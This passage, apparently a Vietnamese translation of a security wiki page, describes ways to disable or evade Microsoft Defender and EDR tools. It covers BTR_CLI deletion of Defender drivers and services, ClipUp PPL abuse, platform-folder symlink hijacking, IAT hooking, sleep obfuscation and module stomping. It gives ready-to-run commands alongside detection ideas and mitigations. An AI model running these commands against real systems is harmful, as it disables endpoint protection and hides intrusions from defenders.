### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Quy trình `BTR_CLI` và khoảng thời gian khởi động sớm

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) triển khai toàn bộ chuỗi: trích xuất `BTR.sys` từ Defender trên máy cục bộ, tạo `<random>.sys:changelist` và một luồng phản hồi, tuần tự hóa/tính checksum/mã hóa các hành động nối tiếp, tạo trực tiếp khóa registry dịch vụ, rồi gọi `NtLoadDriver` cho `-trigger now` hoặc để trình điều khiển khởi động cùng hệ thống với `-trigger boot`. Việc dàn dựng trực tiếp qua registry tránh đường dẫn `CreateServiceW` thông thường của SCM và do đó **không** tạo ra Sự kiện cài đặt dịch vụ ID 7045. Các tệp do quá trình khởi động kích hoạt có thể được xóa sau đó bằng `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` không dùng được vì BTR thực hiện I/O tệp từ `DriverEntry` trước khi ngăn xếp lưu trữ và liên kết `SystemRoot` sẵn sàng. Thay vào đó, `Start=1` cùng nhóm `Boot Bus Extender` có độ ưu tiên cao sẽ chạy ở Giai đoạn 1: NTFS đã có thể sử dụng, nhưng nhiều trình điều khiển bảo mật khởi động cùng hệ thống và dịch vụ EDR ở chế độ người dùng vẫn chưa được khởi tạo. Các bộ lọc khởi động như `WdFilter` có thể đã được tải, nhưng BTR có thể xóa tệp nhị phân hoặc cấu hình dịch vụ của chúng trước lần khởi động tiếp theo, đồng thời xóa tệp thực thi dịch vụ trước khi SCM khởi chạy chúng. ELAM không khắc phục được lỗ hổng này vì BTR chạy sau khi đánh giá các thành phần khởi động và có chữ ký Microsoft hợp lệ.<sup>[[36]](#references)</sup>

Nhiều hành động được thực thi trong một giao dịch. PoC thêm Action 1 vào đầu danh sách cho đường dẫn được mã hóa cứng `\SystemRoot\Temp\BootClean.log`: BTR tạo nhật ký này, sau đó xử lý yêu cầu xóa chính nó và xóa nhật ký trước khi dỡ tải. Điều này làm giảm bằng chứng, trong khi đặt phản hồi vào `<random>.sys:<random>.dat` cho phép xóa trình điều khiển cùng cả hai luồng dữ liệu.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Các tương quan phát hiện có tín hiệu cao

Các quy tắc chỉ dựa trên chữ ký và danh sách chặn trình điều khiển dễ bị tổn thương của Microsoft không giải quyết được việc lạm dụng chức năng BTR vốn được thiết kế sẵn. Hãy ưu tiên các tương quan hành vi sau, đồng thời phân biệt nguồn gốc Defender hợp lệ với một trình khởi chạy tùy ý.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Việc tạo `.sys:changelist` là dấu hiệu phổ biến trong quá trình chuẩn bị BTR. ADS `.dat` gắn với cùng tệp `.sys` đặc biệt đáng ngờ vì Defender hợp lệ thường đặt dữ liệu phản hồi bên dưới `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 không có System 7045:** Tương quan việc tạo trực tiếp `HKLM\SYSTEM\CurrentControlSet\Services\<random>` chứa `Args=...:changelist` và `Group=Boot Bus Extender` với việc không có sự kiện cài đặt SCM tương ứng.
- **Sysmon 6 -> 23:** Tương quan việc tải trình điều khiển BTR đã biết từ nguồn gốc không phải Defender với thao tác xóa tệp tiếp theo do `System`/PID 4 thực hiện, đặc biệt đối với các tệp nhị phân bảo mật.
- **Sysmon 11 -> 23:** Cảnh báo khi `\SystemRoot\Temp\BootClean.log` được tạo rồi xóa nhanh chóng bởi `System`/PID 4.
- Hạn chế và kiểm tra việc cấp/bật `SeLoadDriverPrivilege`; chỉ riêng chữ ký Microsoft là chưa đủ để tin cậy khi trình điều khiển của công cụ bảo mật được chuẩn bị bởi `cmd.exe`, PowerShell hoặc một tiến trình không xác định.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Lạm dụng Protected Process Light (PPL) để can thiệp AV/EDR bằng LOLBIN

Protected Process Light (PPL) thực thi hệ thống phân cấp người ký/cấp độ, theo đó chỉ các tiến trình được bảo vệ có cấp độ ngang bằng hoặc cao hơn mới có thể can thiệp lẫn nhau. Về mặt tấn công, nếu có thể khởi chạy hợp lệ một tệp nhị phân hỗ trợ PPL và kiểm soát các đối số của nó, bạn có thể biến chức năng vô hại (ví dụ: ghi nhật ký) thành một nguyên hàm ghi bị giới hạn, nguyên hàm ghi được PPL hậu thuẫn nhắm vào các thư mục được bảo vệ mà AV/EDR sử dụng.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Điều kiện để một tiến trình chạy dưới dạng PPL
- Tệp EXE đích (và mọi DLL được tải) phải được ký bằng EKU hỗ trợ PPL.
- Tiến trình phải được tạo bằng CreateProcess với các cờ: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Phải yêu cầu cấp độ bảo vệ tương thích với người ký của tệp nhị phân (ví dụ: `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` cho người ký phần mềm chống mã độc, `PROTECTION_LEVEL_WINDOWS` cho người ký Windows). Cấp độ không phù hợp sẽ khiến quá trình tạo thất bại.

Xem thêm phần giới thiệu tổng quan về PP/PPL và bảo vệ LSASS tại đây:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Công cụ khởi chạy
- Trình trợ giúp mã nguồn mở: CreateProcessAsPPL (chọn cấp độ bảo vệ và chuyển tiếp đối số đến tệp EXE đích):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Mẫu sử dụng:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Nguyên thủy LOLBIN: ClipUp.exe
- Tệp nhị phân hệ thống đã ký `C:\Windows\System32\ClipUp.exe` tự khởi chạy và chấp nhận tham số để ghi tệp nhật ký vào đường dẫn do bên gọi chỉ định.
- Khi được khởi chạy dưới dạng tiến trình PPL, thao tác ghi tệp được hỗ trợ bởi PPL.
- ClipUp không thể phân tích đường dẫn có chứa dấu cách; hãy dùng đường dẫn ngắn 8.3 để trỏ đến các vị trí thường được bảo vệ.

Trợ giúp về đường dẫn ngắn 8.3
- Liệt kê tên ngắn: dùng `dir /x` trong từng thư mục cha.
- Suy ra đường dẫn ngắn trong cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Chuỗi lạm dụng (khái quát)
1) Khởi chạy LOLBIN có khả năng chạy PPL (ClipUp) với `CREATE_PROTECTED_PROCESS` bằng trình khởi chạy (ví dụ: CreateProcessAsPPL).
2) Truyền đối số đường dẫn nhật ký của ClipUp để buộc tạo tệp trong thư mục AV được bảo vệ (ví dụ: Defender Platform). Dùng tên ngắn 8.3 nếu cần.
3) Nếu tệp nhị phân đích thường đang mở/bị AV khóa khi chạy (ví dụ: MsMpEng.exe), hãy lên lịch ghi tệp lúc khởi động, trước khi AV chạy, bằng cách cài đặt một dịch vụ tự khởi động luôn chạy sớm hơn. Xác minh thứ tự khởi động bằng Process Monitor (ghi nhật ký khởi động).
4) Khi khởi động lại, thao tác ghi được PPL hỗ trợ sẽ diễn ra trước khi AV khóa các tệp nhị phân của nó, làm hỏng tệp đích và ngăn không cho khởi động.

Lệnh gọi mẫu (đường dẫn đã được lược bỏ/rút gọn để đảm bảo an toàn):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Ghi chú và hạn chế
- Bạn không thể kiểm soát nội dung ClipUp ghi ngoài vị trí ghi; nguyên thủy này phù hợp để làm hỏng tệp hơn là chèn nội dung chính xác.
- Cần quyền quản trị viên cục bộ/SYSTEM để cài đặt/khởi động dịch vụ và cần có thời gian để khởi động lại.
- Thời điểm là yếu tố then chốt: tệp đích không được mở; thực thi lúc khởi động giúp tránh khóa tệp.

Phát hiện
- Tạo tiến trình `ClipUp.exe` với các đối số bất thường, đặc biệt khi tiến trình cha là trình khởi chạy không tiêu chuẩn, vào khoảng thời gian khởi động.
- Các dịch vụ mới được cấu hình để tự khởi động những tệp nhị phân đáng ngờ và luôn khởi chạy trước Defender/AV. Điều tra việc tạo/sửa đổi dịch vụ trước các sự cố khởi động Defender.
- Giám sát tính toàn vẹn tệp của các tệp nhị phân/thư mục Platform của Defender; chú ý việc tiến trình có cờ protected-process tạo/sửa đổi tệp bất thường.
- Dữ liệu đo từ xa ETW/EDR: tìm các tiến trình được tạo bằng `CREATE_PROTECTED_PROCESS` và việc các tệp nhị phân không phải AV sử dụng cấp độ PPL bất thường.

Biện pháp giảm thiểu
- WDAC/Code Integrity: hạn chế các tệp nhị phân đã ký nào được phép chạy dưới dạng PPL và dưới tiến trình cha nào; chặn việc gọi ClipUp ngoài các ngữ cảnh hợp lệ.
- Vệ sinh dịch vụ: hạn chế việc tạo/sửa đổi các dịch vụ tự khởi động và giám sát thao túng thứ tự khởi động.
- Đảm bảo đã bật tính năng chống giả mạo của Defender và các biện pháp bảo vệ khởi chạy sớm; điều tra các lỗi khởi động cho thấy tệp nhị phân bị hỏng.
- Cân nhắc tắt tính năng tạo tên ngắn 8.3 trên các ổ đĩa lưu trữ công cụ bảo mật nếu phù hợp với môi trường của bạn (hãy kiểm tra kỹ lưỡng).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Can thiệp Microsoft Defender bằng cách chiếm quyền thư mục phiên bản nền tảng qua symlink

Windows Defender chọn nền tảng để chạy bằng cách liệt kê các thư mục con bên dưới:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Nó chọn thư mục con có chuỗi phiên bản theo thứ tự từ điển cao nhất (ví dụ: `4.18.25070.5-0`), rồi khởi chạy các tiến trình dịch vụ Defender từ đó (đồng thời cập nhật các đường dẫn dịch vụ/registry tương ứng). Cơ chế lựa chọn này tin cậy các mục thư mục, bao gồm cả điểm phân tích lại dạng thư mục (symlink). Quản trị viên có thể lợi dụng điều này để chuyển hướng Defender đến một đường dẫn mà kẻ tấn công có quyền ghi, từ đó thực hiện nạp DLL qua tiến trình khác hoặc làm gián đoạn dịch vụ.<sup>[[21]](#references)[[22]](#references)</sup>

Điều kiện tiên quyết
- Quản trị viên cục bộ (cần thiết để tạo thư mục/symlink bên trong thư mục Platform)
- Có khả năng khởi động lại hoặc kích hoạt Defender chọn lại nền tảng (dịch vụ khởi động lại khi khởi động máy)
- Chỉ cần các công cụ tích hợp sẵn (mklink)

Vì sao cách này có hiệu quả
- Defender chặn thao tác ghi vào các thư mục của chính nó, nhưng cơ chế chọn nền tảng tin cậy các mục thư mục và chọn phiên bản cao nhất theo thứ tự từ điển mà không xác thực rằng đích cuối cùng có trỏ đến đường dẫn được bảo vệ/đáng tin cậy hay không.

Các bước thực hiện (ví dụ)
1) Chuẩn bị một bản sao có thể ghi của thư mục nền tảng hiện tại, chẳng hạn `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Tạo một symlink thư mục có phiên bản cao hơn bên trong Platform, trỏ đến thư mục của bạn:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Kích hoạt quá trình chọn (khuyến nghị khởi động lại):
```cmd
shutdown /r /t 0
```
4) Xác minh rằng MsMpEng.exe (WinDefend) chạy từ đường dẫn đã chuyển hướng:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Bạn sẽ thấy đường dẫn tiến trình mới bên dưới `C:\TMP\AV\` và cấu hình dịch vụ/registry phản ánh vị trí đó.

Các lựa chọn sau khai thác
- Nạp DLL qua tiến trình khác/thực thi mã: thả hoặc thay thế các DLL mà Defender tải từ thư mục ứng dụng của nó để thực thi mã trong các tiến trình Defender. Xem phần bên trên: [Nạp DLL qua tiến trình khác và proxy](#dll-sideloading--proxying).
- Dừng/từ chối dịch vụ: Xóa liên kết tượng trưng phiên bản để khi khởi động lần tiếp theo, đường dẫn đã cấu hình không phân giải được và Defender không thể khởi động:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Lưu ý rằng kỹ thuật này tự nó không giúp leo thang đặc quyền; kỹ thuật này đòi hỏi quyền quản trị.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hook API/IAT + giả mạo ngăn xếp lời gọi bằng PIC (kiểu Crystal Kit)

Đội đỏ có thể chuyển việc né tránh lúc chạy ra khỏi implant C2 và vào chính mô-đun mục tiêu bằng cách hook Import Address Table (IAT) của mô-đun đó, rồi định tuyến các API được chọn qua mã độc lập vị trí (PIC) do kẻ tấn công kiểm soát. Cách này khái quát hóa việc né tránh vượt ra ngoài phạm vi API nhỏ mà nhiều bộ công cụ cung cấp (ví dụ: CreateProcessA), đồng thời mở rộng các biện pháp bảo vệ tương tự cho BOF và DLL hậu khai thác.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Phương pháp tổng quát
- Nạp một blob PIC cùng với mô-đun mục tiêu bằng trình nạp phản chiếu (được thêm vào trước hoặc đi kèm). PIC phải tự chứa và độc lập vị trí.
- Khi DLL máy chủ được nạp, duyệt IMAGE_IMPORT_DESCRIPTOR của nó và vá các mục IAT cho những import được nhắm mục tiêu (ví dụ: CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) để trỏ đến các wrapper PIC gọn nhẹ.
- Mỗi wrapper PIC thực hiện các biện pháp né tránh trước khi chuyển tiếp đến địa chỉ API thực. Các biện pháp né tránh điển hình gồm:
  - Che/giải che bộ nhớ quanh lời gọi (ví dụ: mã hóa các vùng beacon, RWX→RX, đổi tên/ quyền trang bộ nhớ), rồi khôi phục sau lời gọi.
  - Giả mạo ngăn xếp lời gọi: dựng một ngăn xếp có vẻ lành tính rồi chuyển sang API mục tiêu để quá trình phân tích ngăn xếp lời gọi nhận diện được các khung ngăn xếp như mong đợi.<sup>[[9]](#references)</sup>
- Để đảm bảo tương thích, hãy xuất một giao diện để tập lệnh Aggressor (hoặc công cụ tương đương) có thể đăng ký những API cần hook cho Beacon, BOF và DLL hậu khai thác.

Vì sao dùng hook IAT trong trường hợp này
- Hoạt động với mọi mã sử dụng import đã hook, không cần sửa mã công cụ hay dựa vào Beacon để chuyển tiếp các API cụ thể.
- Bao phủ DLL hậu khai thác: hook LoadLibrary* cho phép bạn chặn việc nạp mô-đun (ví dụ: System.Management.Automation.dll, clr.dll) và áp dụng cùng cách che giấu/né tránh ngăn xếp cho các lệnh gọi API của chúng.
- Khôi phục khả năng sử dụng đáng tin cậy các lệnh hậu khai thác tạo tiến trình trước những cơ chế phát hiện dựa trên ngăn xếp lời gọi bằng cách bọc CreateProcessA/W.

Phác thảo hook IAT tối giản (mã giả C/C++ x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Ghi chú
- Áp dụng bản vá sau khi xử lý relocation/ASLR và trước lần đầu sử dụng import. Các trình nạp phản chiếu như TitanLdr/AceLdr minh họa cách hook trong DllMain của mô-đun đã nạp.
- Giữ wrapper nhỏ gọn và an toàn với PIC; phân giải API thực qua giá trị IAT gốc đã lưu trước khi vá hoặc qua LdrGetProcedureAddress.
- Dùng các bước chuyển quyền RW → RX cho PIC và tránh để lại các trang vừa có thể ghi vừa có thể thực thi.

Stub giả mạo ngăn xếp lời gọi
- Các stub PIC kiểu Draugr tạo một chuỗi lời gọi giả (địa chỉ trả về nằm trong các mô-đun lành tính), rồi chuyển sang API thực.
- Cách này đánh bại các cơ chế phát hiện kỳ vọng ngăn xếp chuẩn từ Beacon/BOF khi gọi các API nhạy cảm.
- Kết hợp với kỹ thuật cắt ngăn xếp/ghép ngăn xếp để trở về các khung dự kiến trước phần mở đầu của API.

Tích hợp vào quy trình vận hành
- Đặt loader phản chiếu ở đầu các DLL post-ex để PIC và các hook tự động khởi tạo khi DLL được tải.
- Dùng tập lệnh Aggressor để đăng ký các API mục tiêu, giúp Beacon và BOF được hưởng lợi từ cùng một đường né tránh mà không cần thay đổi mã.

Các cân nhắc về phát hiện/DFIR
- Tính toàn vẹn IAT: các mục được phân giải thành địa chỉ không thuộc image (heap/ẩn danh); xác minh định kỳ các con trỏ import.
- Bất thường trên ngăn xếp: địa chỉ trả về không thuộc các image đã tải; chuyển tiếp đột ngột sang PIC không thuộc image; chuỗi tổ tiên RtlUserThreadStart không nhất quán.
- Dữ liệu đo từ loader: các thao tác ghi vào IAT trong tiến trình, hoạt động DllMain sớm làm thay đổi các thunk import, vùng RX bất ngờ được tạo khi tải.
- Né tránh theo dõi tải image: nếu hook LoadLibrary*, hãy giám sát các lần tải đáng ngờ của assembly tự động hóa/clr có tương quan với các sự kiện che giấu bộ nhớ.

Các khối cấu thành và ví dụ liên quan
- Các loader phản chiếu thực hiện vá IAT trong quá trình tải (ví dụ: TitanLdr, AceLdr)
- Các hook che giấu bộ nhớ (ví dụ: simplehook) và PIC cắt ngăn xếp (stackcutting)
- Các stub giả mạo ngăn xếp lời gọi PIC (ví dụ: Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hook IAT tại thời điểm import + làm rối loạn giấc ngủ (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hook IAT tại thời điểm import thông qua PICO thường trú

Nếu bạn kiểm soát một loader phản chiếu, bạn có thể hook các import **trong** `ProcessImports()` bằng cách thay con trỏ `GetProcAddress` của loader bằng một bộ phân giải tùy chỉnh kiểm tra hook trước:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Tạo một **PICO thường trú** (đối tượng PIC liên tục) vẫn tồn tại sau khi PIC loader tạm thời tự giải phóng.
- Xuất một hàm `setup_hooks()` để ghi đè bộ phân giải import của loader (ví dụ: `funcs.GetProcAddress = _GetProcAddress`).
- Trong `_GetProcAddress`, bỏ qua các import theo ordinal và dùng tra cứu hook dựa trên hash như `__resolve_hook(ror13hash(name))`. Nếu có hook, trả về hook đó; nếu không, chuyển tiếp đến `GetProcAddress` thật.
- Đăng ký các mục tiêu hook tại thời điểm liên kết bằng các mục Crystal Palace `addhook "MODULE$Func" "hook"`. Hook vẫn hợp lệ vì nằm bên trong PICO thường trú.

Cách này tạo ra **chuyển hướng IAT tại thời điểm import** mà không cần vá phần mã của DLL đã tải sau khi tải.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Buộc có import có thể hook khi mục tiêu dùng cách duyệt PEB

Hook tại thời điểm import chỉ được kích hoạt nếu hàm thực sự có trong IAT của mục tiêu. Nếu một mô-đun phân giải API bằng cách duyệt PEB + hash (không có mục nhập import), hãy buộc tạo một import thực để đường dẫn `ProcessImports()` của loader nhận diện được nó:

- Thay việc phân giải export bằng hash (ví dụ: `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) bằng tham chiếu trực tiếp như `&WaitForSingleObject`.
- Trình biên dịch tạo một mục IAT, cho phép chặn khi trình nạp phản chiếu phân giải các mục nhập.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Làm rối hành vi ngủ/nhàn rỗi kiểu Ekko mà không vá `Sleep()`

Thay vì vá `Sleep`, hãy hook **các primitive chờ/IPC thực tế** mà implant sử dụng (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Với thời gian chờ dài, hãy bọc lệnh gọi trong một chuỗi làm rối kiểu Ekko để mã hóa ảnh trong bộ nhớ khi nhàn rỗi:<sup>[[31]](#references)[[27]](#references)</sup>

- Dùng `CreateTimerQueueTimer` để lên lịch một chuỗi callback gọi `NtContinue` với các khung `CONTEXT` được tạo sẵn.
- Chuỗi điển hình (x64): đặt ảnh thành `PAGE_READWRITE` → mã hóa RC4 bằng `advapi32!SystemFunction032` trên toàn bộ ảnh được ánh xạ → thực hiện chờ chặn → giải mã RC4 → **khôi phục quyền theo từng section** bằng cách duyệt các section PE → báo hiệu hoàn tất.
- `RtlCaptureContext` cung cấp một mẫu `CONTEXT`; sao chép mẫu này thành nhiều khung và đặt các thanh ghi (`Rip/Rcx/Rdx/R8/R9`) để gọi từng bước.

Chi tiết vận hành: trả về “thành công” cho các lần chờ dài (ví dụ: `WAIT_OBJECT_0`) để bên gọi tiếp tục trong khi ảnh đang được che giấu. Mẫu này ẩn mô-đun khỏi các trình quét trong những khoảng thời gian nhàn rỗi và tránh dấu hiệu đặc trưng “`Sleep()` bị vá” kinh điển.

Ý tưởng phát hiện (dựa trên telemetry)
- Các đợt callback `CreateTimerQueueTimer` trỏ đến `NtContinue`.
- `advapi32!SystemFunction032` được dùng trên các bộ đệm lớn, liên tục, có kích thước bằng ảnh.
- `VirtualProtect` trên phạm vi lớn, sau đó khôi phục quyền tùy chỉnh theo từng section.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Đăng ký CFG lúc chạy cho các gadget làm rối trạng thái ngủ

Trên các mục tiêu bật CFG, cú nhảy gián tiếp đầu tiên vào một gadget giữa hàm như `jmp [rbx]` hoặc `jmp rdi` thường sẽ khiến tiến trình gặp sự cố với `STATUS_STACK_BUFFER_OVERRUN` vì gadget không có trong siêu dữ liệu CFG của mô-đun. Để duy trì các chuỗi kiểu Ekko/Kraken bên trong các tiến trình được tăng cường bảo vệ:<sup>[[30]](#references)</sup>

- Đăng ký mọi đích gián tiếp mà chuỗi sử dụng với `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` và các mục `CFG_CALL_TARGET_VALID`.
- Đối với địa chỉ bên trong các ảnh đã tải (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` phải bắt đầu tại **địa chỉ cơ sở của ảnh** và bao phủ **toàn bộ kích thước ảnh**.
- Đối với các vùng được ánh xạ thủ công/PIC/bị ghi đè, hãy dùng **địa chỉ cơ sở của vùng cấp phát** và kích thước cấp phát.
- Đánh dấu không chỉ gadget điều phối mà cả các hàm xuất được tiếp cận gián tiếp (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, các syscall chờ/sự kiện) và mọi section thực thi do kẻ tấn công kiểm soát sẽ trở thành đích gián tiếp.

Điều này biến các chuỗi ngủ kiểu ROP/JOP từ “chỉ hoạt động trong các tiến trình không bật CFG” thành một primitive có thể tái sử dụng cho `explorer.exe`, trình duyệt, `svchost.exe` và các điểm cuối khác được biên dịch với `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Giả mạo ngăn xếp an toàn với CET cho các luồng ở trạng thái ngủ

Thay thế toàn bộ `CONTEXT` dễ bị phát hiện và có thể gây lỗi trên các hệ thống CET Shadow Stack vì `Rip` bị giả mạo vẫn phải khớp với ngăn xếp bóng phần cứng. Một mẫu che giấu trạng thái ngủ an toàn hơn là:<sup>[[30]](#references)</sup>

- Chọn một luồng khác trong cùng tiến trình và đọc giới hạn ngăn xếp `NT_TIB` / TEB của luồng đó (`StackBase`, `StackLimit`) thông qua `NtQueryInformationThread`.
- Sao lưu TEB/TIB thực của luồng hiện tại.
- Thu thập ngữ cảnh ngủ thực tế bằng `GetThreadContext`.
- Chỉ sao chép **duy nhất** `Rip` thực tế vào ngữ cảnh giả mạo, giữ nguyên trạng thái `Rsp`/ngăn xếp đã giả mạo.
- Trong khoảng thời gian ngủ, sao chép `NT_TIB` của luồng giả mạo vào TEB hiện tại để trình duyệt ngăn xếp tháo ngăn xếp trong phạm vi ngăn xếp hợp lệ.
- Sau khi chờ xong, khôi phục TIB và ngữ cảnh luồng ban đầu.

Cách này duy trì con trỏ lệnh nhất quán với CET, đồng thời đánh lừa các trình duyệt ngăn xếp của EDR vốn dựa vào siêu dữ liệu ngăn xếp trong TEB để xác thực quá trình tháo ngăn xếp.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Phương án thay thế dựa trên APC: Kraken Mask

Nếu cơ chế điều phối hàng đợi bộ định thời quá dễ bị nhận diện qua chữ ký, có thể thực hiện cùng chuỗi ngủ-mã hóa-giả mạo-khôi phục từ một luồng trợ giúp đang bị tạm dừng bằng APC được xếp hàng:<sup>[[27]](#references)</sup>

- Tạo một luồng trợ giúp với `NtTestAlert` làm điểm vào.
- Xếp hàng các khung `CONTEXT`/APC đã chuẩn bị bằng `NtQueueApcThread` và xử lý hết chúng bằng `NtAlertResumeThread`.
- Lưu trạng thái chuỗi trên heap thay vì ngăn xếp của luồng trợ giúp để tránh làm cạn ngăn xếp luồng mặc định 64 KB.
- Dùng `NtSignalAndWaitForSingleObject` để phát tín hiệu sự kiện bắt đầu và chặn một cách nguyên tử.
- Tạm dừng luồng chính trước khi khôi phục TIB/ngữ cảnh (`NtSuspendThread` → khôi phục → `NtResumeThread`) để thu hẹp khoảng thời gian tranh chấp mà trình quét có thể bắt gặp ngăn xếp mới được khôi phục một phần.

Cách này thay chữ ký `CreateTimerQueueTimer` + `NtContinue` bằng chữ ký luồng trợ giúp/APC, đồng thời vẫn giữ các mục tiêu che giấu bằng RC4 và giả mạo ngăn xếp.

Ý tưởng phát hiện bổ sung
- Gọi `NtSetInformationVirtualMemory` với `VmCfgCallTargetInformation` ngay trước khi ngủ, chờ hoặc điều phối APC.
- Dùng `GetThreadContext`/`SetThreadContext` bao quanh `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` hoặc `ConnectNamedPipe`.
- Gọi `NtQueryInformationThread`, rồi ghi trực tiếp vào các giới hạn ngăn xếp TEB/TIB của luồng hiện tại.
- Các chuỗi `NtQueueApcThread`/`NtAlertResumeThread` gián tiếp gọi đến `SystemFunction032`, `VirtualProtect` hoặc các hàm trợ giúp khôi phục quyền truy cập của phân đoạn.
- Lặp đi lặp lại việc dùng các chữ ký gadget ngắn như `FF 23` (`jmp [rbx]`) hoặc `FF E7` (`jmp rdi`) làm điểm chuyển hướng điều phối bên trong các mô-đun đã ký.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Ghi đè mô-đun chính xác

Kỹ thuật ghi đè mô-đun thực thi payload từ **phần `.text` của một DLL đã được ánh xạ trong tiến trình đích** , thay vì cấp phát vùng nhớ thực thi riêng dễ bị chú ý hoặc tải một DLL hy sinh mới. Đích ghi đè nên là một **ảnh đã tải, được hỗ trợ bởi tệp trên đĩa** , có vùng mã đủ để chứa payload mà không làm hỏng các đường dẫn mã mà tiến trình vẫn cần.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Lựa chọn mục tiêu đáng tin cậy

Ghi đè một cách ngây thơ lên các mô-đun phổ biến như `uxtheme.dll` hoặc `comctl32.dll` rất mong manh: DLL có thể chưa được tải vào tiến trình từ xa, còn vùng mã quá nhỏ sẽ khiến tiến trình gặp sự cố. Quy trình đáng tin cậy hơn là:

1. Liệt kê các mô-đun của tiến trình đích và lập **danh sách chỉ gồm tên** các DLL đã được tải.
2. Trước tiên, hãy tạo payload và ghi lại **kích thước chính xác tính bằng byte** của nó.
3. Quét các DLL tiềm năng trên đĩa và so sánh **`.text` `Misc_VirtualSize`** của phần PE với kích thước payload. Điều này quan trọng hơn kích thước tệp vì nó phản ánh kích thước của phần thực thi **khi được ánh xạ vào bộ nhớ**.
4. Phân tích **Bảng địa chỉ xuất (EAT)** và chọn RVA của một hàm được xuất làm độ lệch bắt đầu stomp.
5. Tính **phạm vi ảnh hưởng**: nếu payload vượt quá ranh giới của hàm được chọn, nó sẽ ghi đè các mục xuất liền kề được bố trí phía sau hàm đó trong bộ nhớ.

Các công cụ hỗ trợ trinh sát/lựa chọn thường gặp ngoài thực tế:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Ghi chú vận hành
- Ưu tiên các DLL **đã được tải** trong tiến trình từ xa để tránh dấu hiệu giám sát do `LoadLibrary`/tải ảnh bất ngờ.
- Ưu tiên các hàm xuất mà ứng dụng đích hiếm khi thực thi; nếu không, các luồng mã thông thường có thể đi qua những byte đã bị stomp trước hoặc sau khi tạo luồng.
